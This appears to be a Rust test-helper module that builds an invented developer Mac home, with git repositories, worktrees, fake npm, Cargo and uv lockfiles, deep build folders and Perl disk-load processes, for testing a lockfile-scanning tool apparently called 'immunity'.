pub fn write_npm_lock_at(dir: &Path, packages: &[(String, String)]) {
    fs::create_dir_all(dir).unwrap();
    let mut f = BufWriter::new(File::create(dir.join("package-lock.json")).unwrap());
    writeln!(f, r#"{{"lockfileVersion": 3, "packages": {{"#).unwrap();
    for (i, (name, ver)) in packages.iter().enumerate() {
        let comma = if i + 1 < packages.len() { "," } else { "" };
        writeln!(
            f,
            r#"  "node_modules/{name}": {{"version": "{ver}", "resolved": "https://registry.npmjs.org/{name}/-/{name}-{ver}.tgz"}}{comma}"#
        )
        .unwrap();
    }
    writeln!(f, "}}}}").unwrap();
    f.flush().unwrap();
}

/// Writes an invented `Cargo.lock` (version 4) inside `dir` without creating `.git`.
pub fn write_cargo_lock_at(dir: &Path, packages: &[(String, String)]) {
    fs::create_dir_all(dir).unwrap();
    let mut f = BufWriter::new(File::create(dir.join("Cargo.lock")).unwrap());
    writeln!(f, "version = 4").unwrap();
    for (name, ver) in packages {
        writeln!(
            f,
            "\n[[package]]\nname = \"{name}\"\nversion = \"{ver}\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\""
        )
        .unwrap();
    }
    f.flush().unwrap();
}

/// Writes an invented `uv.lock` (version 1) inside `dir` without creating `.git`.
pub fn write_uv_lock_at(dir: &Path, packages: &[(String, String)]) {
    fs::create_dir_all(dir).unwrap();
    let mut f = BufWriter::new(File::create(dir.join("uv.lock")).unwrap());
    writeln!(f, "version = 1\nrevision = 3\nrequires-python = \">=3.12\"").unwrap();
    let sha = "1".repeat(64);
    for (name, ver) in packages {
        let norm = name.replace('-', "_");
        writeln!(
            f,
            "\n[[package]]\nname = \"{name}\"\nversion = \"{ver}\"\nsource = {{ registry = \"https://pypi.org/simple\" }}\nwheels = [{{ url = \"https://files.pythonhosted.org/packages/3a/1b/{HASH_PATH}/{norm}-{ver}-py3-none-any.whl\", hash = \"sha256:{sha}\" }}]"
        )
        .unwrap();
    }
    f.flush().unwrap();
}

/// Finds Apple's `git` inside the active developer tools folder via `/usr/bin/xcode-select
/// --print-path`, matching `src/git_hooks.rs` (`developer_dir`) without ever invoking the
/// `/usr/bin/git` install shim. Returns `None` when no developer folder answers.
pub fn developer_git() -> Option<PathBuf> {
    let out = Command::new("/usr/bin/xcode-select")
        .env_clear()
        .current_dir("/")
        .arg("--print-path")
        .stdin(Stdio::null())
        .stderr(Stdio::null())
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    let text = std::str::from_utf8(&out.stdout).ok()?;
    let dir = PathBuf::from(text.trim_end_matches('\n'));
    if !dir.is_absolute() {
        return None;
    }
    let git = dir.join("usr/bin/git");
    git.is_file().then_some(git)
}

/// Runs `git` with a clean environment, an invented `HOME`, invented author/committer, no signing,
/// no hooks, and no global or system config.
pub fn run_git(git: &Path, git_home: &Path, cwd: &Path, args: &[&str]) {
    let out = Command::new(git)
        .env_clear()
        .env("HOME", git_home)
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_AUTHOR_NAME", "Example Author")
        .env("GIT_AUTHOR_EMAIL", "author@example.invalid")
        .env("GIT_COMMITTER_NAME", "Example Author")
        .env("GIT_COMMITTER_EMAIL", "author@example.invalid")
        .env("GIT_AUTHOR_DATE", "2026-06-01T12:00:00Z")
        .env("GIT_COMMITTER_DATE", "2026-06-01T12:00:00Z")
        .current_dir(cwd)
        .stdin(Stdio::null())
        .args([
            "-c",
            "commit.gpgsign=false",
            "-c",
            "tag.gpgsign=false",
            "-c",
            "core.hooksPath=/dev/null",
            "-c",
            "init.defaultBranch=main",
            "-c",
            "gc.auto=0",
        ])
        .args(args)
        .output()
        .expect("failed to execute developer git");
    assert!(
        out.status.success(),
        "git {:?} failed in {} ({:?}):\nstdout: {}\nstderr: {}",
        args,
        cwd.display(),
        out.status.code(),
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
}

/// Tracked lockfile paths created in every `large_mac` checkout across depths 1, 3, 4 and 5
/// (relative to the checkout root).
pub const TRACKED_LOCKFILES: [&str; 12] = [
    "d1-npm/package-lock.json",
    "d1-cargo/Cargo.lock",
    "d1-py/uv.lock",
    "d3/a/npm/package-lock.json",
    "d3/a/cargo/Cargo.lock",
    "d3/a/py/uv.lock",
    "d4/a/b/npm/package-lock.json",
    "d4/a/b/cargo/Cargo.lock",
    "d4/a/b/py/uv.lock",
    "d5/a/b/c/npm/package-lock.json",
    "d5/a/b/c/cargo/Cargo.lock",
    "d5/a/b/c/py/uv.lock",
];

/// Built-output folder names ignored by `.gitignore` and populated with deep folder trees.
pub const BUILT_TREE_NAMES: [&str; 5] = ["dist", "build", "out", ".next", "coverage"];

/// Dimensions of an invented `large_mac` home: `repos` git repositories, `worktrees_per_repo`
/// linked worktrees per repository under `.agents/worktrees/<name>`, and `built_folders_per_tree`
/// folders in each of the five built-output trees (`BUILT_TREE_NAMES`).
#[derive(Clone, Copy, Debug)]
pub struct LargeMacSpec {
    pub repos: usize,
    pub worktrees_per_repo: usize,
    pub built_folders_per_tree: usize,
    pub ignored_dep_folders: usize,
}

impl LargeMacSpec {
    pub fn total_checkouts(self) -> usize {
        self.repos * (1 + self.worktrees_per_repo)
    }
}

/// Summary of the invented home built by `build_large_mac`.
/// Removes the `dev/repo-*` trees in parallel on `Drop` (including on panic) so teardown of
/// millions of files finishes quickly before `Scratch::drop` cleans up the remainder.
pub struct LargeMacLayout {
    /// Absolute paths of every checkout (each main repo and its linked worktrees), sorted.
    pub checkouts: Vec<PathBuf>,
    /// Path to the Claude Code sessions root naming all linked worktrees so `agent-folders` finds
    /// them during `immunity run`.
    pub sessions_root: PathBuf,
    /// Total folders created across all checkouts.
    pub folders_made: usize,
    dev_dir: PathBuf,
}

impl Drop for LargeMacLayout {
    fn drop(&mut self) {
        let Ok(entries) = fs::read_dir(&self.dev_dir) else {
            return;
        };
        let dirs: Vec<PathBuf> = entries.flatten().map(|e| e.path()).collect();
        if dirs.is_empty() {
            return;
        }
        let next = AtomicUsize::new(0);
        let workers = std::thread::available_parallelism()
            .map(usize::from)
            .unwrap_or(4)
            .min(12)
            .min(dirs.len());
        std::thread::scope(|s| {
            for _ in 0..workers {
                let next = &next;
                let dirs = &dirs;
                s.spawn(move || {
                    loop {
                        let i = next.fetch_add(1, Ordering::Relaxed);
                        if i >= dirs.len() {
                            break;
                        }
                        let _ = fs::remove_dir_all(&dirs[i]);
                    }
                });
            }
        });
    }
}

/// Builds an invented developer Mac home with real git repositories, linked worktrees in
/// `.agents/worktrees/<name>`, tracked and untracked lockfiles at depths 1, 3, 4 and 5,
/// `.gitignore`, deep built trees (`dist`, `build`, `out`, `.next`, `coverage`) reaching at least
/// eight folders deep, `node_modules` and `target` trees, and lockfile copies inside built trees
/// below depth 4.
pub fn build_large_mac(mac: &StandMac, git: &Path, spec: LargeMacSpec) -> LargeMacLayout {
    let git_home = mac.scratch.join("git-home");
    fs::create_dir_all(&git_home).unwrap();
    let sessions_root = mac.home().join(".claude/projects");
    fs::create_dir_all(&sessions_root).unwrap();
    let dev_dir = mac.home().join("dev");
    fs::create_dir_all(&dev_dir).unwrap();

    let next_repo = AtomicUsize::new(0);
    let total_folders = AtomicUsize::new(0);
    let workers = std::thread::available_parallelism()
        .map(usize::from)
        .unwrap_or(4)
        .min(12)
        .min(spec.repos.max(1));

    let per_worker: Vec<Vec<PathBuf>> = std::thread::scope(|s| {
        let mut handles = Vec::with_capacity(workers);
        for _ in 0..workers {
            let next_repo = &next_repo;
            let total_folders = &total_folders;
            let dev_dir = &dev_dir;
            let sessions_root = &sessions_root;
            let git_home = &git_home;
            handles.push(s.spawn(move || {
                let mut local_checkouts = Vec::new();
                loop {
                    let r = next_repo.fetch_add(1, Ordering::Relaxed);
                    if r >= spec.repos {
                        break;
                    }
                    let (paths, folders) =
                        build_one_repo(dev_dir, sessions_root, git, git_home, r, spec);
                    local_checkouts.extend(paths);
                    total_folders.fetch_add(folders, Ordering::Relaxed);
                }
                local_checkouts
            }));
        }
        handles.into_iter().map(|h| h.join().unwrap()).collect()
    });

    let mut checkouts: Vec<PathBuf> = per_worker.into_iter().flatten().collect();
    checkouts.sort();
    LargeMacLayout {
        checkouts,
        sessions_root,
        folders_made: total_folders.load(Ordering::Relaxed),
        dev_dir,
    }
}

fn build_one_repo(
    dev_dir: &Path,
    sessions_root: &Path,
    git: &Path,
    git_home: &Path,
    repo_idx: usize,
    spec: LargeMacSpec,
) -> (Vec<PathBuf>, usize) {
    let repo_name = format!("repo-{repo_idx:03}");
    let repo_dir = dev_dir.join(&repo_name);
    fs::create_dir_all(&repo_dir).unwrap();

    // Initialize real git repository with tracked lockfiles at depths 1, 3, 4 and 5 and .gitignore.
    run_git(git, git_home, &repo_dir, &["init", "-q"]);
    fs::write(
        repo_dir.join(".gitignore"),
        "dist/\nbuild/\nout/\n.next/\ncoverage/\nnode_modules/\ntarget/\n.agents/\n",
    )
    .unwrap();
    write_tracked_lockfiles(&repo_dir);
    run_git(git, git_home, &repo_dir, &["add", "."]);
    run_git(
        git,
        git_home,
        &repo_dir,
        &["commit", "-q", "-m", "initial invented project"],
    );

    let mut checkouts = Vec::with_capacity(1 + spec.worktrees_per_repo);
    checkouts.push(repo_dir.clone());

    let wt_parent = repo_dir.join(".agents/worktrees");
    if spec.worktrees_per_repo > 0 {
        fs::create_dir_all(&wt_parent).unwrap();
    }

    let mut session_lines = String::new();
    for w in 0..spec.worktrees_per_repo {
        let wt_name = format!("wt-{w:02}");
        let wt_rel = format!(".agents/worktrees/{wt_name}");
        let branch = format!("worktree-{w:02}");
        run_git(
            git,
            git_home,
            &repo_dir,
            &["worktree", "add", "-q", "-b", &branch, &wt_rel],
        );
        let wt_dir = wt_parent.join(&wt_name);
        session_lines.push_str(&format!("{{\"cwd\":\"{}\"}}\n", wt_dir.display()));
        checkouts.push(wt_dir);
    }

    if !session_lines.is_empty() {
        let sess_dir = sessions_root.join(&repo_name);
        fs::create_dir_all(&sess_dir).unwrap();
        fs::write(sess_dir.join("session.jsonl"), session_lines).unwrap();
    }

    let mut folders = 0usize;
    for checkout in &checkouts {
        folders += populate_untracked_and_built(checkout, spec);
    }
    (checkouts, folders)
}

fn write_tracked_lockfiles(checkout: &Path) {
    let pkgs = |prefix: &str| -> Vec<(String, String)> {
        vec![
            (format!("{prefix}-00"), "1.2.0".to_string()),
            (format!("{prefix}-01"), "1.2.0".to_string()),
        ]
    };
    // Depth 1
    write_npm_lock_at(&checkout.join("d1-npm"), &pkgs("npm-t-d1"));
    write_cargo_lock_at(&checkout.join("d1-cargo"), &pkgs("crate-t-d1"));
    write_uv_lock_at(&checkout.join("d1-py"), &pkgs("pypi-t-d1"));
    // Depth 3
    write_npm_lock_at(&checkout.join("d3/a/npm"), &pkgs("npm-t-d3"));
    write_cargo_lock_at(&checkout.join("d3/a/cargo"), &pkgs("crate-t-d3"));
    write_uv_lock_at(&checkout.join("d3/a/py"), &pkgs("pypi-t-d3"));
    // Depth 4
    write_npm_lock_at(&checkout.join("d4/a/b/npm"), &pkgs("npm-t-d4"));
    write_cargo_lock_at(&checkout.join("d4/a/b/cargo"), &pkgs("crate-t-d4"));
    write_uv_lock_at(&checkout.join("d4/a/b/py"), &pkgs("pypi-t-d4"));
    // Depth 5
    write_npm_lock_at(&checkout.join("d5/a/b/c/npm"), &pkgs("npm-t-d5"));
    write_cargo_lock_at(&checkout.join("d5/a/b/c/cargo"), &pkgs("crate-t-d5"));
    write_uv_lock_at(&checkout.join("d5/a/b/c/py"), &pkgs("pypi-t-d5"));
}

fn populate_untracked_and_built(checkout: &Path, spec: LargeMacSpec) -> usize {
    let mut folders = 0usize;
    let pkgs = |prefix: &str| -> Vec<(String, String)> {
        vec![(format!("{prefix}-00"), "1.2.0".to_string())]
    };

    // Untracked lockfiles across depths 1, 3, 4 and 5 (outside built trees).
    write_npm_lock_at(&checkout.join("u1-npm"), &pkgs("npm-u-d1"));
    write_cargo_lock_at(&checkout.join("u3/a/cargo"), &pkgs("crate-u-d3"));
    write_uv_lock_at(&checkout.join("u4/a/b/py"), &pkgs("pypi-u-d4"));
    write_npm_lock_at(&checkout.join("u5/a/b/c/npm"), &pkgs("npm-u-d5"));
    // Count the tracked + untracked lockfile subdirectories (~34 folders).
    folders += 34;

    // Built output trees under five tool folder names, each reaching at least depth 8 with
    // `spec.built_folders_per_tree` folders and small files in every folder.
    for name in BUILT_TREE_NAMES {
        folders += build_deep_tree(&checkout.join(name), spec.built_folders_per_tree, true);
    }

    // `node_modules` and `target` trees of their own (reaching depth 8).
    for name in ["node_modules", "target"] {
        folders += build_deep_tree(&checkout.join(name), spec.ignored_dep_folders, true);
    }

    // Copies of lockfiles inside the built trees below depth 4 (at depth 6).
    write_npm_lock_at(&checkout.join("dist/l2/l3/l4/l5/l6"), &pkgs("npm-built-d6"));
    write_cargo_lock_at(
        &checkout.join("build/l2/l3/l4/l5/l6"),
        &pkgs("crate-built-d6"),
    );
    write_uv_lock_at(
        &checkout.join(".next/l2/l3/l4/l5/l6"),
        &pkgs("pypi-built-d6"),
    );

    folders
}

/// Creates a tree of `target_folders.max(8)` folders rooted at `root` (depth 1), always reaching
/// at least depth 8 (`root/l2/l3/l4/l5/l6/l7/l8`), placing the extra folders below depth 4
/// (depths 5..=8) so built output lies below `lockfiles::MAX_DEPTH`. Writes two small files in
/// each folder when `with_files` is true.
pub fn build_deep_tree(root: &Path, target_folders: usize, with_files: bool) -> usize {
    const SMALL_A: &[u8] = b"/* invented built artifact chunk */\nexport const v = 1;\n";
    const SMALL_B: &[u8] = b"{\"version\":3,\"sources\":[\"invented.ts\"],\"mappings\":\"AAAA\"}\n";
    let write_files = |dir: &Path| {
        if with_files {
            fs::write(dir.join("a.js"), SMALL_A).unwrap();
            fs::write(dir.join("b.map"), SMALL_B).unwrap();
        }
    };

    let target = target_folders.max(8);
    let mut made = 0usize;

    // Spine reaching depth 8: root (1) -> l2 (2) -> ... -> l8 (8).
    let mut cur = root.to_path_buf();
    fs::create_dir_all(&cur).unwrap();
    write_files(&cur);
    made += 1;
    let mut depth4 = root.to_path_buf();
    for lvl in 2..=8 {
        cur = cur.join(format!("l{lvl}"));
        fs::create_dir_all(&cur).unwrap();
        write_files(&cur);
        made += 1;
        if lvl == 4 {
            depth4 = cur.clone();
        }
    }

    // Fill the remaining folders below depth 4 (at depths 5, 6, 7 and 8).
    let mut group = 0usize;
    while made < target {
        let d5 = depth4.join(format!("g{group:03}"));
        fs::create_dir_all(&d5).unwrap();
        write_files(&d5);
        made += 1;
        group += 1;
        'group_loop: for m in 0..4usize {
            if made >= target {
                break;
            }
            let d6 = d5.join(format!("m{m:02}"));
            fs::create_dir_all(&d6).unwrap();
            write_files(&d6);
            made += 1;
            for n in 0..4usize {
                if made >= target {
                    break 'group_loop;
                }
                let d7 = d6.join(format!("n{n:02}"));
                fs::create_dir_all(&d7).unwrap();
                write_files(&d7);
                made += 1;
                for k in 0..4usize {
                    if made >= target {
                        break 'group_loop;
                    }
                    let d8 = d7.join(format!("k{k:02}"));
                    fs::create_dir_all(&d8).unwrap();
                    write_files(&d8);
                    made += 1;
                }
            }
        }
    }
    made
}

/// Guard that keeps the disk busy with child processes that write + `fsync` files and recursively
/// list a large scratch tree in a loop. Every child is killed by its own PID and reaped on
/// `stop()` or `Drop`, even on panic.
pub struct DiskLoad {
    children: Vec<Child>,
}

impl DiskLoad {
    pub fn start(io_dir: &Path, tree_dir: &Path, writers: usize, listers: usize) -> DiskLoad {
        fs::create_dir_all(io_dir).unwrap();
        let writer_script = r#"
use strict;
use warnings;
use IO::Handle;
my ($dir, $id) = @ARGV;
my $buf = "x" x 65536;
my $i = 0;
while (1) {
    my $p = "$dir/w-$id-" . ($i % 8) . ".dat";
    if (open(my $fh, ">", $p)) {
        print $fh $buf;
        $fh->flush();
        $fh->sync();
        close($fh);
    }
    $i++;
}
"#;
        let lister_script = r#"
use strict;
use warnings;
my ($root) = @ARGV;
while (1) {
    my @stack = ($root);
    while (my $d = pop @stack) {
        if (opendir(my $dh, $d)) {
            while (defined(my $e = readdir($dh))) {
                next if $e eq "." || $e eq "..";
                my $p = "$d/$e";
                push @stack, $p if -d $p && !-l $p;
            }
            closedir($dh);
        }
    }
}
"#;
        let mut load = DiskLoad {
            children: Vec::with_capacity(writers + listers),
        };
        for id in 0..writers {
            let child = Command::new("/usr/bin/perl")
                .args(["-e", writer_script])
                .arg(io_dir)
                .arg(id.to_string())
                .stdin(Stdio::null())
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .spawn()
                .expect("failed to spawn disk writer perl process");
            load.children.push(child);
        }
        for _ in 0..listers {
            let child = Command::new("/usr/bin/perl")
                .args(["-e", lister_script])
                .arg(tree_dir)
                .stdin(Stdio::null())
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .spawn()
                .expect("failed to spawn disk lister perl process");
            load.children.push(child);
        }
        load
    }

    pub fn count(&self) -> usize {
        self.children.len()
    }

    pub fn stop(mut self) {
        self.kill_all();
    }

    fn kill_all(&mut self) {
        for child in &mut self.children {
            let pid = child.id() as libc::pid_t;
            // SAFETY: pid belongs to a child process spawned by this guard.
            unsafe { libc::kill(pid, libc::SIGKILL) };
        }
        for child in &mut self.children {
            let _ = child.wait();
        }
        self.children.clear();
    }
}

impl Drop for DiskLoad {
    fn drop(&mut self) {
        self.kill_all();
    }
}

/// Fetches every match from `immunity matches --json --system-root <sys>` across all pages
/// (`more == true`).
pub fn all_matches_json(mac: &StandMac, store: &Path) -> Vec<Value> {
    let sys = mac.sys().to_string_lossy().into_owned();
    let mut out = Vec::new();
    let mut after: Option<String> = None;
    loop {
        let mut args = vec!["matches", "--system-root", sys.as_str()];
        if let Some(ref cursor) = after {
            args.push("--after");
            args.push(cursor.as_str());
        }
        let page = mac.contract_json(store, &args);
        if let Some(arr) = page["matches"].as_array() {
            out.extend(arr.iter().cloned());
        }
        if page["more"].as_bool() == Some(true)
            && let Some(next) = page["continue_after"].as_str()
        {
            after = Some(next.to_string());
        } else {
            break;
        }
    }
    out
}

/// Checks whether a parsed `Status` JSON value (from `immunity run --json`) reports a finished
/// check whose `last_run` equals `last_finished_run` and is no longer running.
pub fn is_finished_check_outcome(v: &Value) -> bool {
    v["running"].as_bool() == Some(false)
        && v["last_run"]["id"].is_string()
        && v["last_run"]["finished_at"].is_i64()
        && v["last_finished_run"]["check"]["id"] == v["last_run"]["id"]
        && v["last_finished_run"]["check"]["finished_at"].is_i64()
}
